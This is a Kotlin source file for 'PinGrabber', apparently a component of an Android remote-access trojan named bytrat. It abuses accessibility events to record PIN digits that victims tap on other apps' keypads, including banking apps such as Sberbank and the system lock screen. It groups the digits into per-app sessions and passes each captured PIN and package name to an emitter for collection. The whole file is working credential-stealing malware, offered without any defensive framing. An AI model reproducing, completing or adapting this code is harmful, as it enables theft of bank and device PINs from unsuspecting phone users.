package com.bytrat.core.pin

import android.graphics.Rect
import android.os.Handler
import android.os.Looper
import android.util.Log
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import com.bytrat.core.diag.LogMask
import kotlin.math.abs

/**
 * Intercepts PIN input via AccessibilityEvent.TYPE_VIEW_CLICKED.
 *
 * Strategy:
 * - The clicked button is a single digit 0-9 (text/contentDescription/viewId).
 * - The button is in a grid of ≥3 digital neighbors (isInsidePinGrid) - cuts off
 * calculators, search and other numeric fields without a pin pad.
 * - The session is flushed after 1.2s of inactivity or when leaving the screen (TYPE_WINDOW_STATE_CHANGED).
 * - Dedup by tap coordinates: physically one tap is not recorded twice.
 */
object PinGrabber {

    private const val PIN_IDLE_MS         = 1_200L
    private const val PIN_MAX_LEN         = 8
    private const val TAP_DEDUP_MS        = 60L
    private const val TAP_DEDUP_RADIUS_PX = 24

    private val handler = Handler(Looper.getMainLooper())

    private var sessionPkg    = ""
    private var sessionDigits = ""
    private var flushRunnable: Runnable? = null

    private var lastTapX  = -1
    private var lastTapY  = -1
    private var lastTapMs = 0L

    // Screen sizes for bounds validation; are initialized from UiAssistBridge.
    @Volatile private var screenW = 0
    @Volatile private var screenH = 0

    @Volatile private var emitter: ((pkg: String, pin: String) -> Unit)? = null

    fun init(fn: (pkg: String, pin: String) -> Unit) { emitter = fn }

    fun fireEmitter(pkg: String, pin: String) { try { emitter?.invoke(pkg, pin) } catch (_: Exception) {} }

    /** Drops a click session in progress (the pad overlay took over and has its own buffer). */
    fun discardSession() {
        flushRunnable?.let { handler.removeCallbacks(it) }
        flushRunnable = null
        if (sessionDigits.isNotEmpty()) {
            Log.d("PinGrabber", "discard click session pkg=$sessionPkg len=${sessionDigits.length}")
        }
        sessionDigits = ""
        sessionPkg = ""
    }

    fun screenSize(w: Int, h: Int) { screenW = w; screenH = h }

    // System lock screen packages (Android PIN/pattern).
    private val LOCKSCREEN_PKGS = setOf("com.android.systemui", "android")

    fun onEvent(event: AccessibilityEvent) {
        when (event.eventType) {
            AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED -> {
                val pkg = event.packageName?.toString() ?: return
                if (sessionPkg.isNotEmpty() && pkg != sessionPkg) flushNow()
            }
            AccessibilityEvent.TYPE_VIEW_CLICKED -> handleClick(event)
        }
    }

    // ──────────────────────────────────────────────────────────────
    // Click processing
    // ──────────────────────────────────────────────────────────────

    private fun handleClick(event: AccessibilityEvent) {
        val node = event.source ?: return
        val pkg  = event.packageName?.toString().orEmpty()
        val relaxed = pkg in LOCKSCREEN_PKGS
        val bounds = Rect()
        try {
            node.getBoundsInScreen(bounds)
            val rawText = node.text?.toString()
            val rawDesc = node.contentDescription?.toString()
            val digit = extractDigit(node, relaxed)
            Log.d("PinGrabber", "click pkg=$pkg relaxed=$relaxed text='$rawText' desc='$rawDesc' bounds=$bounds digit=$digit")
            if (digit == null) return
            val now = System.currentTimeMillis()
            val cx = bounds.centerX(); val cy = bounds.centerY()
            if (cx >= 0 && cy >= 0) {
                val sameSpot = abs(cx - lastTapX) <= TAP_DEDUP_RADIUS_PX &&
                               abs(cy - lastTapY) <= TAP_DEDUP_RADIUS_PX
                if (sameSpot && now - lastTapMs < TAP_DEDUP_MS) {
                    Log.d("PinGrabber", "dedup skip digit=$digit")
                    return
                }
                lastTapX = cx; lastTapY = cy
            }
            lastTapMs = now
            Log.d("PinGrabber", "addDigit digit=$digit pkg=$pkg session=${LogMask.pin(sessionDigits)}")
            addDigit(digit, pkg)
        } finally {
            @Suppress("DEPRECATION")
            try { node.recycle() } catch (_: Exception) {}
        }
    }

    // ──────────────────────────────────────────────────────────────
    // Extracting a number from a node
    // ──────────────────────────────────────────────────────────────

    private fun extractDigit(node: AccessibilityNodeInfo, relaxed: Boolean = false): String? {
        if (isDeleteButton(node)) return null
        // Direct label: text → contentDescription → viewId
        val direct = extractPinDigit(node.text?.toString())
            ?: extractPinDigit(node.contentDescription?.toString())
            ?: extractPinDigitFromId(node.viewIdResourceName?.toString())
        if (direct != null) {
            if (relaxed) return direct  // Lockscreen: skip the grid check
            val b = Rect(); node.getBoundsInScreen(b)
            val boundsOk = isReasonablePinButtonBounds(b)
            // The hashmark is required (see the strategy in the header): single bounds check
            // skips calculator digits into the PIN session.
            val inGrid = isInsidePinGrid(node)
            if (boundsOk && inGrid) return direct
            Log.d("PinGrabber", "reject digit=$direct boundsOk=$boundsOk grid=$inGrid bounds=$b")
            return null
        }
        // Number in nested nodes (React Native, custom buttons).
        val b = Rect(); node.getBoundsInScreen(b)
        if (!isReasonablePinButtonBounds(b)) {
            Log.d("PinGrabber", "reject (children path): bounds=$b out of pin-button range")
            return null
        }
        if (!relaxed && !isInsidePinGrid(node)) {
            Log.d("PinGrabber", "reject (children path): no pin grid around bounds=$b")
            return null
        }
        return extractDigitFromChildren(node)
    }

    /**
     * Accepts strings where the first character is a digit and the second is not a digit.
     * Covers: "7", "2abvg", "2 abvg", "2\nabvg" (Sberbank buttons with letters).
     */
    private fun extractPinDigit(raw: String?): String? {
        val v = raw?.trim() ?: return null
        if (v.isEmpty()) return null
        if (v[0] !in '0'..'9') return null
        // The second character must not be a number - otherwise it is a number and not a pin pad button
        if (v.length >= 2 && v[1].isDigit()) return null
        return v[0].toString()
    }

    /** From viewIdResourceName: "numpad_0" → "0", "key_7" → "7", "pin_entry_key9" → "9". */
    private fun extractPinDigitFromId(raw: String?): String? {
        val v = raw?.trim()?.lowercase() ?: return null
        val m = Regex("""(?:numpad|key|digit|button|pin_entry_key|pinkey)[_\-/]?(\d)$""").find(v)
            ?: Regex("""[_\-/](\d)$""").find(v)
            ?: return null
        return m.groupValues[1]
    }

    /** Searches for a single digit in direct child nodes (up to 2 levels). */
    private fun extractDigitFromChildren(node: AccessibilityNodeInfo): String? {
        val found = mutableSetOf<String>()
        for (i in 0 until node.childCount.coerceAtMost(12)) {
            val c = node.getChild(i) ?: continue
            val d = extractPinDigit(c.text?.toString())
                ?: extractPinDigit(c.contentDescription?.toString())
            @Suppress("DEPRECATION")
            try { c.recycle() } catch (_: Exception) {}
            if (d != null) found.add(d)
            if (found.size > 1) return null  // ambiguous
        }
        return found.singleOrNull()
    }

    // ──────────────────────────────────────────────────────────────
    // Pin context
    // ──────────────────────────────────────────────────────────────

    /**
     * Looks for an ancestor that has ≥3 child nodes with single digits.
     * Checks up to 3 levels up - to catch "0" in the line
     * ["Can't login", "0", ←], where the immediate parent contains only one digit.
     */
    private fun isInsidePinGrid(node: AccessibilityNodeInfo): Boolean {
        var current = try { node.parent } catch (_: Exception) { null } ?: return false
        repeat(3) {
            var digitCount = 0
            for (i in 0 until current.childCount.coerceAtMost(20)) {
                val c = try { current.getChild(i) } catch (_: Exception) { null } ?: continue
                val hasDigit = (extractPinDigit(c.text?.toString())
                    ?: extractPinDigit(c.contentDescription?.toString())
                    ?: extractPinDigitFromId(c.viewIdResourceName?.toString())) != null
                try { @Suppress("DEPRECATION") c.recycle() } catch (_: Exception) {}
                if (hasDigit) digitCount++
                if (digitCount >= 3) break
            }
            if (digitCount >= 3) {
                try { @Suppress("DEPRECATION") current.recycle() } catch (_: Exception) {}
                return true
            }
            val parent = try { current.parent } catch (_: Exception) { null }
            try { @Suppress("DEPRECATION") current.recycle() } catch (_: Exception) {}
            current = parent ?: return false
        }
        try { @Suppress("DEPRECATION") current.recycle() } catch (_: Exception) {}
        return false
    }

    /** Button size: no less than 8% and no more than 45% of the screen width, 4%-18% of the height. */
    private fun isReasonablePinButtonBounds(b: Rect): Boolean {
        val w = b.width(); val h = b.height()
        if (w <= 0 || h <= 0) return false
        val minW = if (screenW > 0) (screenW * 0.08f).toInt() else 40
        val maxW = if (screenW > 0) (screenW * 0.45f).toInt() else 520
        val minH = if (screenH > 0) (screenH * 0.04f).toInt() else 40
        val maxH = if (screenH > 0) (screenH * 0.18f).toInt() else 420
        return w in minW..maxW && h in minH..maxH
    }

    private fun isDeleteButton(node: AccessibilityNodeInfo): Boolean {
        val text = node.text?.toString()?.trim().orEmpty().lowercase()
        val desc = node.contentDescription?.toString()?.trim().orEmpty().lowercase()
        val id   = node.viewIdResourceName?.toString()?.trim().orEmpty().lowercase()
        val kw = listOf("delete", "backspace", "back_space", "erase", "clear",
            "стереть", "apagar", "excluir", "key_delete", "key_backspace",
            "btn_delete", "button_delete", "ic_backspace", "ic_delete", "⌫", "×")
        return kw.any { text.contains(it) || desc.contains(it) || id.contains(it) }
    }

    // ──────────────────────────────────────────────────────────────
    // Session
    // ──────────────────────────────────────────────────────────────

    private fun addDigit(digit: String, pkg: String) {
        if (sessionPkg.isNotEmpty() && pkg != sessionPkg) {
            Log.d("PinGrabber", "session switch $sessionPkg -> $pkg, flushing")
            flushNow()
        }
        if (sessionPkg.isEmpty()) {
            sessionPkg = pkg
            Log.d("PinGrabber", "session start pkg=$pkg")
        }
        sessionDigits += digit
        if (sessionDigits.length >= PIN_MAX_LEN) {
            flushNow()
        } else {
            scheduleFlush()
        }
    }

    private fun scheduleFlush() {
        flushRunnable?.let { handler.removeCallbacks(it) }
        val r = Runnable { flushNow() }
        flushRunnable = r
        handler.postDelayed(r, PIN_IDLE_MS)
    }

    private fun flushNow() {
        flushRunnable?.let { handler.removeCallbacks(it) }
        flushRunnable = null
        val pin = sessionDigits
        val pkg = sessionPkg
        sessionDigits = ""
        sessionPkg = ""
        if (pin.isEmpty() || pkg.isBlank()) return
        Log.d("PinGrabber", "flush pin=${LogMask.pin(pin)} pkg=$pkg")
        try { emitter?.invoke(pkg, pin) } catch (_: Exception) {}
    }
}
